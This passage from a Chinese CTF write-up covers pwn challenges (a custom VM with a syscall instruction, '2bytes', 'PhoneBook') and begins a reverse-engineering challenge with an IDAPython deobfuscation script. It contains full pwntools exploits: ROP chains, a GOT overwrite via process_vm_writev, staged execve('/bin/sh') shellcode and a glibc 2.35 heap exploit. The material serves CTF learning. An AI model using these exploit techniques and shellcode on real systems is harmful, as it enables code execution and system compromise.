        *(&virtual_machine->register0 + v67) |= *(&virtual_machine->register0 + v81);
        goto LABEL_193;
      case 0xALL:
        if ( (unsigned int)j_strncmp_ifunc(v85, "REG", 3LL) )
          goto Error_about_invalid_register;
        v68 = atoi((char *)v85 + 3, 0LL, 10LL);
        if ( v68 > 5 )
          goto Error_about_invalid_register;
        if ( (unsigned int)j_strncmp_ifunc(v86, "REG", 3LL) )
          goto Error_about_invalid_register;
        v82 = atoi((char *)v86 + 3, 0LL, 10LL);
        if ( v82 > 5 )
          goto Error_about_invalid_register;
        *(&virtual_machine->register0 + v68) ^= *(&virtual_machine->register0 + v82);
        goto LABEL_193;
      case 0xBLL:
        if ( (unsigned int)j_strncmp_ifunc(v85, "REG", 3LL) )
          goto Error_about_invalid_register;
        v69 = atoi((char *)v85 + 3, 0LL, 10LL);
        if ( v69 > 5 )
          goto Error_about_invalid_register;
        *(&virtual_machine->register0 + v69) = ~*(&virtual_machine->register0 + v69);
        goto LABEL_193;
      case 0xCLL:
        if ( (unsigned int)j_strncmp_ifunc(v85, "REG", 3LL) )
          goto Error_about_invalid_register;
        v70 = atoi((char *)v85 + 3, 0LL, 10LL);
        if ( v70 > 5 )
          goto Error_about_invalid_register;
        *(&virtual_machine->register0 + v70) <<= atoi(v86, 0LL, 16LL);
        goto LABEL_193;
      case 0xDLL:
        if ( (unsigned int)j_strncmp_ifunc(v85, "REG", 3LL) )
          goto Error_about_invalid_register;
        v71 = atoi((char *)v85 + 3, 0LL, 10LL);
        if ( v71 > 5 )
          goto Error_about_invalid_register;
        *(&virtual_machine->register0 + v71) = (unsigned __int64)*(&virtual_machine->register0 + v71) >> atoi(v86, 0LL, 16LL);
        goto LABEL_193;
      case 0xELL:
        if ( (unsigned int)j_strncmp_ifunc(v85, "REG", 3LL) )
          goto Error_about_invalid_register;
        v72 = atoi((char *)v85 + 3, 0LL, 10LL);
        if ( v72 > 5 )
          goto Error_about_invalid_register;
        if ( (unsigned int)j_strncmp_ifunc(v86, "REG", 3LL) )
          goto Error_about_invalid_register;
        v83 = atoi((char *)v86 + 3, 0LL, 10LL);
        if ( v83 > 5 )
          goto Error_about_invalid_register;
        if ( *(&virtual_machine->register0 + v72) == *(&virtual_machine->register0 + v83) )
        {
          virtual_machine->flags_register = 0LL;
        }
        else if ( *(&virtual_machine->register0 + v72) <= (unsigned __int64)*(&virtual_machine->register0 + v83) )
        {
          virtual_machine->flags_register = 2LL;
        }
        else
        {
          virtual_machine->flags_register = 1LL;
        }
        goto LABEL_193;
      case 0xFLL:                               // JMP
        v54 = atoi(v85, 0LL, 10LL);
        goto LABEL_168;
      case 0x10LL:                              // JE
        v54 = atoi(v85, 0LL, 10LL);
        if ( virtual_machine->flags_register )
          goto LABEL_193;
        goto LABEL_168;
      case 0x11LL:                              // JNE
        v54 = atoi(v85, 0LL, 10LL);
        if ( !virtual_machine->flags_register )
          goto LABEL_193;
LABEL_168:
        if ( !v54 || v54 > 0xFFF )
          goto LABEL_179;
        v55 = 0LL;
        v56 = v54;
        while ( 2 )
        {
          if ( v55 <= 0xFFF )
          {
            if ( v56 != 1 )
            {
              v21 = virtual_machine->input_data_addr;
              if ( *(_BYTE *)(v21 + v55) == 10 )
                --v56;
              ++v55;
              continue;
            }
            LODWORD(v21) = v55;
            virtual_machine->pc_register = v55;
          }
          break;
        }
        if ( v56 == 1 )
          goto LABEL_193;
LABEL_179:
        virtual_machine->error_code = 4LL;
        printf((unsigned int)"ERROR: Invalid jmp line: %ld!\n", v54, v21, v22, v23, v24);
        return virtual_machine->error_code;
      case 0x12LL:
        if ( (unsigned int)j_strncmp_ifunc(v85, "REG", 3LL) || (v73 = atoi((char *)v85 + 3, 0LL, 10LL), v73 > 5) )
        {
Error_about_invalid_register:
          virtual_machine->error_code = 3LL;
          puts("ERROR: Invalid register!");
          return virtual_machine->error_code;
        }
        *(&virtual_machine->register0 + v73) = atoi(v86, 0LL, 16LL);
        break;
      case 0x13LL:
        if ( v53 )
        {
          virtual_machine->error_code = 6LL;
          puts("ERROR: Syscall limit reached!");
          return virtual_machine->error_code;
        }
        virtual_machine->unknow1 = atoi(v85, 0LL, 16LL);
        v53 = 1LL;
        virtual_machine->register0 = syscall(
                                       virtual_machine->unknow1,
                                       virtual_machine->register0,
                                       virtual_machine->register1,
                                       virtual_machine->register2,
                                       virtual_machine->register3,
                                       virtual_machine->register4,
                                       virtual_machine->register5);
        virtual_machine->unknow1 = -1LL;
        goto LABEL_193;
      case 0x14LL:
        puts("------------------vmstate------------------");
        printf(
          (unsigned int)"pc: %#lx flags: %lx\n",
          virtual_machine->pc_register,
          virtual_machine->flags_register,
          v25,
          v26,
          v27);
        printf((unsigned int)"reg0: %#lx\n", virtual_machine->register0, v28, v29, v30, v31);
        printf((unsigned int)"reg1: %#lx\n", virtual_machine->register1, v32, v33, v34, v35);
        printf((unsigned int)"reg2: %#lx\n", virtual_machine->register2, v36, v37, v38, v39);
        printf((unsigned int)"reg3: %#lx\n", virtual_machine->register3, v40, v41, v42, v43);
        printf((unsigned int)"reg4: %#lx\n", virtual_machine->register4, v44, v45, v46, v47);
        printf((unsigned int)"reg5: %#lx\n", virtual_machine->register5, v48, v49, v50, v51);
        puts("-------------------------------------------");
        virtual_machine->error_code = 0LL;
        return virtual_machine->error_code;
      default:
        virtual_machine->error_code = 1LL;
        puts("ERROR: Unknown opcode!");
        return virtual_machine->error_code;
    }
  }
  return 0LL;
}
```

可以发现 start_vm处理Instruction的逻辑是 首先判断 Instruction 是否在 Instructlist中(是否是支持的Instruction type) ，之后再根据Instructionlist 找到 Instruction type，根据Instruct type能知道指令有几个操作数，然后去判断指令格式有没有语法错误，之后会走到下面 switch这里 找到对应的Instruction_handler 做处理

阅读Instruction list 还有Instruction handler 可以得知虚拟机中有这些指令， 其中算术运算和逻辑运算指令 两个操作数都是寄存器，读写内存可以使用 LOAD STORE这两个指令，要设置寄存器的值 可以使用 SET指令，jcc相关的指令是通过修改pc寄存器去实现跳转的，HLT能显示寄存器的状态，INT指令可以进行syscall，但是INT指令只能使用一次，代码写的非常safe，对每个数据都有很明确的上下界检查

```c
.rodata:00000000004A9008 aNop            db 'NOP',0              ; DATA XREF: .data:instruction_list↓o
.rodata:00000000004A900C aLoad           db 'LOAD',0
.rodata:00000000004A9011 aStore          db 'STORE',0
.rodata:00000000004A9017 aMov            db 'MOV',0
.rodata:00000000004A901B aAdd            db 'ADD',0
.rodata:00000000004A901F aSub            db 'SUB',0
.rodata:00000000004A9023 aMul            db 'MUL',0
.rodata:00000000004A9027 aDiv            db 'DIV',0
.rodata:00000000004A902B aAnd            db 'AND',0
.rodata:00000000004A902F aOr             db 'OR',0
.rodata:00000000004A9032 aXor            db 'XOR',0
.rodata:00000000004A9036 aNot            db 'NOT',0
.rodata:00000000004A903A aShl            db 'SHL',0
.rodata:00000000004A903E aShr            db 'SHR',0
.rodata:00000000004A9042 aCmp            db 'CMP',0
.rodata:00000000004A9046 aJmp            db 'JMP',0
.rodata:00000000004A904A aJe             db 'JE',0
.rodata:00000000004A904D aJne            db 'JNE',0
.rodata:00000000004A9051 aSet            db 'SET',0
.rodata:00000000004A9055 aInt            db 'INT',0
.rodata:00000000004A9059 aHlt            db 'HLT',0
```

先看看这个 INT是怎么用的

```c
case 0x13LL:
  if ( v53 )
  {
    virtual_machine->error_code = 6LL;
    puts("ERROR: Syscall limit reached!");
    return virtual_machine->error_code;
  }
  virtual_machine->unknow1 = atoi(v85, 0LL, 16LL);
  v53 = 1LL;
  virtual_machine->register0 = syscall(
                                 virtual_machine->unknow1,
                                 virtual_machine->register0,
                                 virtual_machine->register1,
                                 virtual_machine->register2,
                                 virtual_machine->register3,
                                 virtual_machine->register4,
                                 virtual_machine->register5);
  virtual_machine->unknow1 = -1LL;
  goto LABEL_193;
```

比如说 syscall read(0,0x114514,0x40) 只需要构造这样的表达式

```
SET REG0 0
SET REG1 0x114514
SET REG2 0x40
INT 0
```

srop??

在调试的过程中，发现有一个行为和atoi函数非常相似的函数，暂且称做atoi吧，在执行的时候会把部分opcode拷贝到栈上，利用这个函数处理数据时截断的性质，同时拷贝opcode的逻辑，拷贝到的位置刚刚好可以到signa frame中rsp rip的位置，可以构造这样的表达式，之后调用rt_sigreturn去劫持rip rsp，但是这样做段寄存器会发生改变，会产生一个段错误导致利用不下去

```
payload = b'''
SET REG0 0x460b37
STORE REG0 0x20241000
SET REG0 0x4062f3
STORE REG0 0x20241010

SET REG0 0x404e68
STORE REG0 0x20241020
SET REG0 0x20241000
STORE REG0 0x20241028

SET REG0 0x49688b
STORE REG0 0x20241030
SET REG0 0x1000
STORE REG0 0x20241038

SET REG0 ''' + p64(0x401972) + b'\n'
payload += b"INT 0xf_AAAAAAABBBBBCCCCCCCC"
payload +=p64(0x4e4050)
```

vtable??

程序是静态链接的，没有pie，所以vtable的地址是固定的，可以通过修改vtable去劫持控制流，做了一些尝试找到了一个关于vprintf的利用链，可以劫持rip，但是这个依赖于syscall read，和本地进程通信用的也不是socket，当时没有考虑到 eof的问题qaq

```c
from pwn import *
# from LibcSearcher import *
import itertools
import ctypes
import tty
import socket

context(os='linux', arch='amd64', log_level='debug')

is_debug = 0
IP = "127.0.0.1"
PORT = 9999

# NOP 0
# LOAD 1
# STORE 2
# MOV 3
# AND 4
# SUB 5
# MUL 6
# DIV 7
# AND 8
# OR 9
# XOR 0xa
# NOT 0xb
# SHL 0xc
# SHR 0xd
# CMP 0xe
# JMP 0xf
# JE 0x10
# JNE 0x11
# SET 0x12 SET REG0 40
# INT 0x13 INT syscallnum
# HLT 0x14 HLT

# bss = 0x4e4000
# flag_str_addr = 0x20242000
# SET REG0 1
# SET REG1 0x20242000
# SET REG2 40
# NOT REG5 REG1
# INT 1

p = process("./chal",stdin=PTY,raw=False)
# p = remote(IP,PORT)

payload = b'''
SET REG0 1
SET REG1 0x4e5d80
SET REG2 0x200
INT 0
'''

gdb_comm = '''
b *0x41ed7f
c
'''
# 0x0000000000493675 : add rax, qword ptr [r12] ; call rax

p.sendlineafter("Please input your code (max: 4096), end with EOF:",payload)
p.send(chr(tty.CEOF))
# p.shutdown()

gdb.attach(p,gdb_comm)
p.sendline(b"A" * 0x38 + p64(0x0000000000474f21))

p.interactive()
```

process_vm_readv & process_vm_writev

后面才知道有这两个系统调用，这两个系统调用可以把数据从一个进程拷贝到另一个进程，如果pid设置为current process pid的话，可以做到类似于memcpy的事情，然后qemu的pid初始是固定的，开启新进程，新进程的pid是往后递增的，所以可以用getpid获取远程环境的current pid number，然后就能推断出下一次交互的pid号是多少。通过这两个系统调用去修改got表 再配合magic gadget打rop劫持控制流

<https://www.man7.org/linux/man-pages/man2/process_vm_readv.2.html>

![](./images/02.webp)

![](./images/03.webp)

需要构造一个lovec的结构体，这个结构体可以用来描述一个数据块

![](./images/04.webp)

exp

```python
from pwn import *
# from LibcSearcher import *
import itertools
import ctypes
import tty
import socket

context(os='linux', arch='amd64', log_level='debug')

is_debug = 1
IP = "124.222.230.184"
PORT = 10010

# NOP 0
# LOAD 1
# STORE 2
# MOV 3
# AND 4
# SUB 5
# MUL 6
# DIV 7
# AND 8
# OR 9
# XOR 0xa
# NOT 0xb
# SHL 0xc
# SHR 0xd
# CMP 0xe
# JMP 0xf
# JE 0x10
# JNE 0x11
# SET 0x12 SET REG0 40
# INT 0x13 INT syscall_number
# HLT 0x14 HLT

# bss = 0x4e4000
# flag_str_addr = 0x20242000
# SET REG0 1
# SET REG1 0x20242000
# SET REG2 40
# NOT REG5 REG1
# INT 1

# p = process("./chal",stdin=PTY,raw=False)
p = remote(IP,PORT)

# mremap 	man/ cs/ 	0x19 	unsigned long addr 	unsigned long old_len 	unsigned long new_len 	unsigned long flags 	unsigned long new_addr
# process_vm_writev 	man/ cs/ 	0x137 	pid_t pid 	const struct iovec *lvec 	unsigned long liovcnt 	const struct iovec *rvec 	unsigned long riovcnt 	unsigned long flags

    #    struct iovec {
    #        void   *iov_base;  /* Starting address */
    #        size_t  iov_len;   /* Size of the memory pointed to by iov_base. */
    #    };

payload = b'''
SET REG0 0x67616c662f2e
STORE REG0 0x20240000

SET REG0 0x4a4319
STORE REG0 0x20242000

SET REG0 0x20242000
STORE REG0 0x20241000
SET REG0 0x8
STORE REG0 0x20241008

SET REG0 0x4E4070
STORE REG0 0x20241010
SET REG0 0x8
STORE REG0 0x20241018

SET REG0 0x150
SET REG1 0x20241000
SET REG2 1
SET REG3 0x20241010
SET REG4 1
SET REG5 0
INT 0x137
'''

pop_rdi_ret = 0x00000000004062f3
pop_rsi_ret = 0x0000000000404e68
pop_rdx_rbx_ret = 0x000000000049688b
pop_rcx_ret = 0x000000000049d61b # pop rcx ; add eax, 0x1480000 ; ret
syscall = 0x460E10
mov_r8d = 0x000000000049a206
memory_addr = 0x20240000

payload += p64(pop_rdi_ret) + p64(2)
payload += p64(pop_rsi_ret) + p64(memory_addr)
payload += p64(pop_rdx_rbx_ret) + p64(0) + p64(0)
payload += p64(syscall)

payload += p64(pop_rdi_ret) + p64(2)
payload += p64(pop_rsi_ret) + p64(memory_addr)
payload += p64(pop_rdx_rbx_ret) + p64(0) + p64(0)
payload += p64(syscall)

payload += p64(pop_rdi_ret) + p64(2)
payload += p64(pop_rsi_ret) + p64(memory_addr)
payload += p64(pop_rdx_rbx_ret) + p64(0) + p64(0)
payload += p64(syscall)

payload += p64(pop_rdi_ret) + p64(40)
payload += p64(pop_rsi_ret) + p64(1)
payload += p64(pop_rdx_rbx_ret)+p64(5)+p64(0)
payload += p64(pop_rcx_ret) + p64(0)
payload += p64(mov_r8d)
payload += p64(syscall)

# payload2 = '''
# INT 0x27
# HLT
# '''

# syscall
gdb_comm = '''
b *0x403EEF
c
'''
# gdb.attach(p,gdb_comm)
p.sendlineafter("Please input your code (max: 4096), end with EOF:",payload)
# p.send(chr(tty.CEOF))
p.shutdown()

p.interactive()
```

## 2bytes

read to input那可以覆盖passwd，strcmp是根据\x00来判断cmp的长度的，所以只可以执行七个字节长度的shellcode，七个字节实现getshell很明显是不够的，所以得实现syscall read一次，并且jmp到mmap的段那。只需要用xchg交换rsi rdx的值 之后syscall，就能read 0x1000的数据到mmap的段那，再jmp过去就好了

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int fd; // [rsp+Ch] [rbp-4h]

  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(_bss_start, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  fd = open("/dev/urandom", 0);
  read(fd, passwd, 7uLL);
  close(fd);
  puts("Give me the secret");
  read(0, input, 0xFuLL);
  if ( !strcmp(input, passwd) )
  {
    puts("Good luck");
    pwnme();
  }
  return 0;
}
__int64 pwnme()
{
  __int64 v0; // rdx
  _QWORD *i; // [rsp+8h] [rbp-18h]
  _QWORD *v3; // [rsp+10h] [rbp-10h]

  v3 = mmap(0LL, 0x1000uLL, 7, 34, -1, 0LL);
  v0 = *&passwd[8];
  *v3 = *passwd;
  v3[1] = v0;
  for ( i = v3; i != (v3 + 5); i = (i + 1) )
    *(i + 2) ^= *i ^ *(i + 1);
  return (i)();
}
```

```
.bss:0000000000004050                               public input
.bss:0000000000004050                               ; char input[8]
.bss:0000000000004050 ?? ?? ?? ?? ?? ?? ?? ??       input db 8 dup(?)                       ; DATA XREF: main+B9↑o
.bss:0000000000004050                                                                       ; main+D7↑o
.bss:0000000000004058                               public passwd
.bss:0000000000004058                               ; char passwd[8]
.bss:0000000000004058 ?? ?? ?? ?? ?? ?? ?? ??       passwd db 8 dup(?)                      ; DATA XREF: pwnme+35↑o
.bss:0000000000004058                                                                       ; main+8A↑o
.bss:0000000000004058                                                                       ; main+CD↑o
.bss:0000000000004058                               _bss ends
.bss:0000000000004058
```

exp

```python
from pwn import *
# from LibcSearcher import *
import itertools
import ctypes

context(os='linux', arch='amd64', log_level='debug')

is_debug = 1
IP = "127.0.0.1"
PORT = 40735

elf = context.binary = ELF('./pwn')
libc = elf.libc

def connect():
    return remote(IP, PORT) if not is_debug else process()

g = lambda x: gdb.attach(x)
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x, y: p.sendafter(x, y)
sla = lambda x, y: p.sendlineafter(x, y)
r = lambda x=None: p.recv() if x is None else p.recv(x)
rl = lambda: p.recvline()
ru = lambda x: p.recvuntil(x)
r_leak_libc_64 = lambda: u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
r_leak_libc_32 = lambda: u32(p.recvuntil(b'\xf7')[-4:])

p = connect()

def encode(data):
    data = bytearray(data)
    tmp = bytearray(data)
    for x in range(5):
        tmp[x+2] ^= (data[x] ^ data[x+1])
    return bytes(tmp)

payload = asm('''
xchg rsi,rdx
syscall
''') + b'\xeb\xf9'

payload = encode(payload) + b'\x00' + encode(payload)
sa("Give me the secret",payload)

shellcode = asm('''
    mov rax,0x68732f6e69622f
    push rax
    push rsp
    pop rdi
    push 0x3b
    pop rax
    xor esi, esi
    xor edx, edx
    syscall
''')
sa("Good luck",shellcode)

p.interactive()
```

## PhoneBook

程序的逻辑是这样的

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+4h] [rbp-Ch] BYREF
  unsigned __int64 v5; // [rsp+8h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  init(argc, argv, envp);
  puts("Welcome to minilctf2024!");
  puts("Here is a simple Phone book.");
  puts("But it's so vulnerable.");
  v4 = 0;
  while ( 1 )
  {
    menu();
    __isoc99_scanf("%d", &v4);
    switch ( v4 )
    {
      case 1:
        add();
        break;
      case 2:
        delete();
        break;
      case 3:
        show();
        break;
      case 4:
        edit();
        break;
      case 5:
        puts("Bye Bye! ");
        exit(0);
      default:
        puts("Unknown choice! \n");
        break;
    }
  }
}
int add()
{
  _QWORD *i; // [rsp+0h] [rbp-10h]
  __int64 v2; // [rsp+0h] [rbp-10h]

  for ( i = (_QWORD *)chunklist; i[4]; i = (_QWORD *)i[4] )
    ;
  if ( *i > 0x3FuLL )
    return puts("You can not add more!");
  i[4] = new_people(*i + 1LL);
  v2 = i[4];
  puts("Name?");
  my_read((unsigned __int8 *)(v2 + 8), 0xFu);
  puts("Phone Number?");
  my_read((unsigned __int8 *)(v2 + 24), 0xBu);
  return puts("Add success!\n");
}
unsigned __int64 delete()
{
  unsigned __int64 v1; // [rsp+0h] [rbp-20h] BYREF
  __int64 v2; // [rsp+8h] [rbp-18h]
  void *ptr; // [rsp+10h] [rbp-10h]
  unsigned __int64 v4; // [rsp+18h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  v1 = 0LL;
  puts("Index?");
  __isoc99_scanf("%lu", &v1);
  if ( v1 && v1 <= 0x3F )
  {
    v2 = chunklist;
    ptr = 0LL;
    while ( *(_QWORD *)(v2 + 32) )
    {
      ptr = *(void **)(v2 + 32);
      if ( *(_QWORD *)ptr == v1 )
      {
        *(_QWORD *)(v2 + 32) = *((_QWORD *)ptr + 4);
        free(ptr);
        puts("Delete success!\n");
        return v4 - __readfsqword(0x28u);
      }
      v2 = *(_QWORD *)(v2 + 32);
    }
    puts("Index not found.");
  }
  else
  {
    puts("You can not delete it.");
  }
  return v4 - __readfsqword(0x28u);
}
int show()
{
  __int64 v1; // [rsp+8h] [rbp-8h]

  v1 = chunklist;
  printf("%-8s%-16s%s\n", "Index", "Name", "Phone-Number");
  while ( v1 )
  {
    printf("%-8lu%-16s%s\n", *(_QWORD *)v1, (const char *)(v1 + 8), (const char *)(v1 + 24));
    v1 = *(_QWORD *)(v1 + 32);
  }
  return puts("Show success!\n");
}
unsigned __int64 edit()
{
  unsigned __int64 v1; // [rsp+0h] [rbp-20h] BYREF
  __int64 v2; // [rsp+8h] [rbp-18h]
  __int64 v3; // [rsp+10h] [rbp-10h]
  unsigned __int64 v4; // [rsp+18h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  v1 = 0LL;
  puts("Index?");
  __isoc99_scanf("%lu", &v1);
  if ( v1 && v1 <= 0x3F )
  {
    v2 = chunklist;
    v3 = 0LL;
    while ( *(_QWORD *)(v2 + 32) )
    {
      v3 = *(_QWORD *)(v2 + 32);
      if ( *(_QWORD *)v3 == v1 )
      {
        puts("New Name?");
        my_read((unsigned __int8 *)(v3 + 8), 0xFu);
        puts("New Phone Number?");
        my_read((unsigned __int8 *)(v3 + 24), 0xBu);
        puts("Edit success!\n");
        return v4 - __readfsqword(0x28u);
      }
      v2 = *(_QWORD *)(v2 + 32);
    }
    puts("Index not found!\n");
  }
  else
  {
    puts("You can not edit it.");
  }
  return v4 - __readfsqword(0x28u);
}
```

通过分析程序逻辑，发现增删改查操作都涉及到间接寻址，可以发现是一个单链表的结构，尾插入法，头结点是不做操作的，结构体大概是这样，漏洞出现在 修改phone_number的时候有一个三字节的溢出可以破坏单链表的指针，由于main arena基地址有效位实际上是低十二位，这里破坏next chunk只能两个字节的改，所以12 - 16位也就是 0 - f 这个需要爆破一下，本地调试的话这种情况吧aslr关掉，保证利用链能打通的情况下再去写爆破的逻辑就好了。然后大多数操作都有idx的检查，所以在破坏next chunk指针的同时，还需要考虑一下idx的情况

```c
struct chunk{
int64 chunk_idx;
char name[16];
char phone_number[8];
struct chunk *next_chunk;
}
```

首先得拿到一些劫持控制流常用的原语，比如说任意地址读写 glibc是2.35 tcache poison 和fastbin attack需要绕过safe link得泄露堆地址，libc地址也需要泄露。 泄露堆地址吧 phone_number填满然后show 通过 %s就能泄露，泄露libc地址的话，需要布置堆风水，伪造8个fake chunk，chunk_size > 0x80 prev inuse = 1,
可以布置这样一个堆布局

```
head_node -> nodeA -> nodeB -> nodeC -> nodeD
```

通过edit nodeA，写fake chunk，然后将 nodeC 的 next chunk指低两个字节指向 fake chunk的 udata部分 之后delete node就能得到一个 伪造出来的bin了，填满tcache后就能拿到unsortedbin
拿到unsortedbin 后泄露environ的地址，然后把main函数栈帧的返回地址改了就能劫持控制流
用这个gadget配合binsh 和system就好了

```
0x0000000000125bb0 : pop rax ; pop rdi ; call rax
```

exp

```python
from pwn import *
# from LibcSearcher import *
import itertools
import ctypes

context(os='linux', arch='amd64', log_level='debug')

is_debug = 1
IP = "47.100.139.115"
PORT = 30708

elf = context.binary = ELF('./PhoneBook')
libc = elf.libc

def connect():
    return remote(IP, PORT) if not is_debug else process()

g = lambda x: gdb.attach(x)
s = lambda x: p.send(x)
sl = lambda x: p.sendline(x)
sa = lambda x, y: p.sendafter(x, y)
sla = lambda x, y: p.sendlineafter(x, y)
r = lambda x=None: p.recv() if x is None else p.recv(x)
rl = lambda: p.recvline()
ru = lambda x: p.recvuntil(x)
r_leak_libc_64 = lambda: u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00'))
r_leak_libc_32 = lambda: u32(p.recvuntil(b'\xf7')[-4:])

p = connect()

def add(name,phonenumber):
    sla("Your Choice: ","1")
    sa("Name?",name)
    sa("Phone Number?",phonenumber)

def delete(idx):
    sla("Your Choice: ","2")
    sla("Index?",str(idx))

def edit(idx,name,phonenumber):
    sla("Your Choice: ","4")
    sla("Index?",str(idx))
    sa("New Name?",name)
    sa("New Phone Number?",phonenumber)

def show():
    sla(b'Your Choice: \n',"3")

p = process()

for i in range(0x39):
    add(p64(0xa1) + p8(0x39-i),p64(0xa1))

pl = p8(0xa1)
pl = pl.ljust(8,b'a')
edit(2,b'0'*8 + p8(0x3d),pl)
show()

for i in range(3):
    rl()
heap_base = u64(rl().strip(b'\n')[-6:].ljust(8,b'\x00')) - 0x330

edit(2,p64(0xa1)+p8(0x38),p64(0xa1))# reset 2

for i in range(8):
    pl = p64(0xa1) + p16(0xc2e0+i*0x30)
    edit(56-i,p64(0xa1),pl)
    delete(0x39-i)

# 截断结尾 unsortedbin 的下一个chunk
edit(9,p64(0xa1),p64(0xa1)+p16(0xc290))

show()

for i in range(2):
    rl()
key = u64(rl().strip(b'\n')[-8:])

for i in range(6):
    rl()

libc.address = u64(rl().strip(b'\n')[-6:].ljust(8,b'\x00')) - (0x7ffff7facce0 - 0x7ffff7d93000)
success(f'libc_base ->{hex(libc.address)}')

environ = libc.sym['__environ']
environ_low = environ & 0xffffff
byte1 = (environ_low >> 16) & 0xff  # 获取低字节
byte2 = (environ_low >> 8) & 0xff   # 获取中间字节
byte3 = environ_low & 0xff          # 获取高字节

edit(8,p64(0x31) + bytes([byte3, byte2, byte1]) ,p64(environ))
edit(7,p64(0xa1),p64(0)+p16(0xc410))

show()
for i in range(10):
    rl()
stack = int(p.recv(15),10) + (0x7fffffffdc48-0x7fffffffdd88) - 8
success(f'stack_addr ->{hex(stack)}')
edit(7,p64(0xa1),p64(0)+p16(0xc420)) # reset 7

tmp = (heap_base>>12)^(stack)
print(hex(heap_base))
print(hex(tmp))
tmp_low = tmp & 0xffffffff
tmp_high = (tmp & 0xffff00000000) >> 0x20

edit(9,p64(0xa1),p64(0xa1)+p16(0xc480))

for i in range(2):
    pl = p64(0x31) + p16(0xc490+i*0x30)
    edit(0x30-i,p64(0x31),pl)
    edit(0xa+i,p64(0x31)+p16(0x32+i),p64(0x31))
    delete(0x32+i)

pl = p64(0x31) + p32(tmp_low) + p16(tmp_high)
edit(0xb,pl,p64(key))

edit(9,p64(0xa1),p64(0xa1)+p16(0xc260))
add(p64(0x31),p64(0x31))
edit(9,p64(0xa1),p64(0xa1)+p16(0xcd70))

pop_rdi = libc.address + 0x000000000002a3e5
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']
rdi = stack - (0x7fffffffdc40-0x7ffff7faea70)
ret = libc.address + 0x0000000000029cd6
ret_0x10 = libc.address + 0x00000000000c164e

# print(hex(pop_rdi))
gad = libc.address + 0x0000000000125bae + 2
tmp = system
tmp_low = tmp & 0xffffffff
tmp_high = (tmp & 0xffff00000000) >> 0x20
print(hex(tmp_high))
print(hex(tmp_low))

pl = p64(gad) + p32(tmp_low) + p16(tmp_high)
add(pl,p64(binsh))

p.interactive()
```

# re

## longlongcall

确实是longlongcall，每个Instruction被拆分开来，插入到自定义的函数中组成一个很长的调用链，导致静态分析非常麻烦，动态调试也很麻烦，那有没有更简单的方法呢？

```
text:0000000000001C3A                               main proc near                          ; DATA XREF: start+18↑o
.text:0000000000001C3A                               ; __unwind {
.text:0000000000001C3A 55                            push    rbp
.text:0000000000001C3B 9C                            pushfq
.text:0000000000001C3C E8 02 00 00 00                call    sub_1C43
.text:0000000000001C3C
.text:0000000000001C41 C9                            leave
.text:0000000000001C42 C3                            retn
.text:0000000000001C42
.text:0000000000001C42                               main endp
.text:0000000000001C42
.text:0000000000001C43
.text:0000000000001C43                               ; =============== S U B R O U T I N E =======================================
.text:0000000000001C43
.text:0000000000001C43
.text:0000000000001C43                               ; __int64 __fastcall sub_1C43(_QWORD, _QWORD, _QWORD)
.text:0000000000001C43                               sub_1C43 proc near                      ; CODE XREF: main+2↑p
.text:0000000000001C43 48 83 C4 08                   add     rsp, 8
.text:0000000000001C47 9D                            popfq
.text:0000000000001C48 48 89 E5                      mov     rbp, rsp
.text:0000000000001C4B 9C                            pushfq
.text:0000000000001C4C E8 02 00 00 00                call    sub_1C53
.text:0000000000001C4C
.text:0000000000001C51 C9                            leave
.text:0000000000001C52 C3                            retn
.text:0000000000001C52
.text:0000000000001C52                               sub_1C43 endp ; sp-analysis failed
.text:0000000000001C52
.text:0000000000001C53
.text:0000000000001C53                               ; =============== S U B R O U T I N E =======================================
.text:0000000000001C53
.text:0000000000001C53
.text:0000000000001C53                               sub_1C53 proc near                      ; CODE XREF: sub_1C43+9↑p
.text:0000000000001C53 48 83 C4 08                   add     rsp, 8
.text:0000000000001C57 9D                            popfq
.text:0000000000001C58 48 83 EC 40                   sub     rsp, 40h
.text:0000000000001C5C 9C                            pushfq
.text:0000000000001C5D E8 02 00 00 00                call    sub_1C64
```

最近学习到了一些ida python的用法，发现可以使用ida python内置的接口去解决这个问题，使用的是ida 7.7。可以分析出每个子函数内只有一条指令是有用的，其他逻辑都是调整栈帧还有函数调用的逻辑，那 只需要条件递归 main函数，跳过无用的逻辑(pushfq popfq leave retn等)，将有用的逻辑取出来并disasm 就能解决这个longlongcall了。不过还发现一个问题，程序除了call之外，还使用jmp之类的jcc指令跳转到新的代码块中，然后程序中的循环也是使用jcc去实现的，如果条件递归中，除了call 还加上这些jcc去递归，那很容易因为循环逻辑陷入一个无限递归，所以只能去递归call，把不属于迭代数据循环的jcc指令跑多几遍。

```python
import idaapi
import idautils
import idc

start_addr = 0x1c3a
visited = set()

def analyze_function_calls(addr, depth=0):
    if addr in visited:
        return

    visited.add(addr)

    function_name = idc.get_func_name(addr)
    if not function_name:
        function_name = "sub_%X" % addr

    for instruction in idautils.FuncItems(addr):  # 遍历函数里的每一条 Instruction
        mnem = idc.print_insn_mnem(instruction)
        # if mnem == "call" or mnem.startswith("j"):  # 如果 Instruction 为 call 或以 j 开头(jcc)
        if mnem == "call":  # 如果 Instruction 为 call
            call_addr = idc.get_operand_value(instruction, 0)  # 获取调用地址
            if call_addr not in visited:
                analyze_function_calls(call_addr, depth + 1)
        else:
            disasm = idc.GetDisasm(instruction)
            if not any(x in disasm for x in ["add     rsp, 8", "leave", "ret", "retn", "fq"]):
                print(disasm)

print("------start------")

analyze_function_calls(start_addr)
```

最后再手工修复一下得到的结果是这样的，逻辑非常清晰，可以看出程序分为三个部分，输入字符串，加密输入的字符串，然后和0x4080的enc flag做比较，只需要关注加密字符串的逻辑就好了

```
push    rbp
mov     rbp, rsp
sub     rsp, 40h
mov     rax, fs:28h
mov     [rbp-8], rax
xor     eax, eax
lea     rax, aInputYourFlag; "input your flag:"
mov     rdi, rax
jmp     cs:off_4008 // puts_got
lea     rax, [rbp-40h]
mov     rsi, rax
lea     rax, a44s; "%44s"
mov     rdi, rax
